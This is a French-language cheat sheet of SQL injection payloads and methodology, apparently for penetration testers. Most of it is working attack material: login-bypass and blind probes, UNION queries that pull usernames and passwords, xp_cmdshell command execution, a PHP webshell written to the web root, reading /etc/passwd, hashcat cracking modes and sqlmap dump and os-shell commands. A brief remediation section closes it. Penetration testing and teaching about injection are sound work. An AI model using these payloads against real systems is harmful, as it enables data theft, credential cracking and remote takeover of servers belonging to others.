---



```markdown
# SQL Injection professionnelle — payloads + méthodologie

## 1. Détection — sondes
- ' OR 1=1--  /  ' OR '1'='1'--  → bypass de login
- ' AND 1=1-- (normal) vs ' AND 1=2-- (différent) → blind boolean
- ' AND SLEEP(5)--  /  WAITFOR DELAY '0:0:5'-- → time-based (mesurer le délai)
- 1' ORDER BY 1-- ... ORDER BY 50 → nombre de colonnes (erreur = dépassement)

## 2. Extraction — UNION
- ' UNION SELECT null,null,...--  (aligner le nombre de colonnes trouvé)
- ' UNION SELECT table_name,null FROM information_schema.tables--
- ' UNION SELECT column_name,null FROM information_schema.columns WHERE table_name='users'--
- ' UNION SELECT username,password FROM users--
- SGBD : MySQL=information_schema / MSSQL=sys.tables / Oracle=all_tables

## 3. Escalade
- MSSQL : 1; EXEC xp_cmdshell 'whoami'-- (stacked queries, nécessite droits sysadmin)
- MySQL : ' UNION SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/shell.php'--
- Lecture fichier : ' UNION SELECT LOAD_FILE('/etc/passwd')--
- Crack des hash extraits : hashcat -m 0 (MD5) / -m 1000 (NTLM) / -m 3200 (bcrypt)

## 4. Automatisation sqlmap
sqlmap -u "http://cible/page.php?id=1" --batch --dbs
sqlmap -u "..." -D nom_db --tables
sqlmap -u "..." -D nom_db -T users --dump
sqlmap -u "..." --os-shell        # si droits écriture (MySQL/MSSQL)

## Étapes complètes
1. Identifier les points d'entrée : paramètres GET/POST, cookies, headers, JSON.
2. Tester chaque point avec les sondes (error → boolean → time).
3. Identifier le SGBD : version(), @@version, banner, erreurs différenciées.
4. Compter les colonnes (ORDER BY, puis UNION avec le bon nombre de null).
5. Extraire : schéma → tables → colonnes → données (priorité : users, tokens, config).
6. Escalader : lecture de fichiers, écriture webshell, xp_cmdshell.
7. Documenter : requête exacte + réponse + impact (CWE-89, CVSS 9.8 vectorisé).

## Remédiation (pour le rapport)
Requêtes préparées (paramétrisées) obligatoires, ORM, moindre privilège SQL,
WAF en défense en profondeur, validation d'entrée, masquage des erreurs serveur.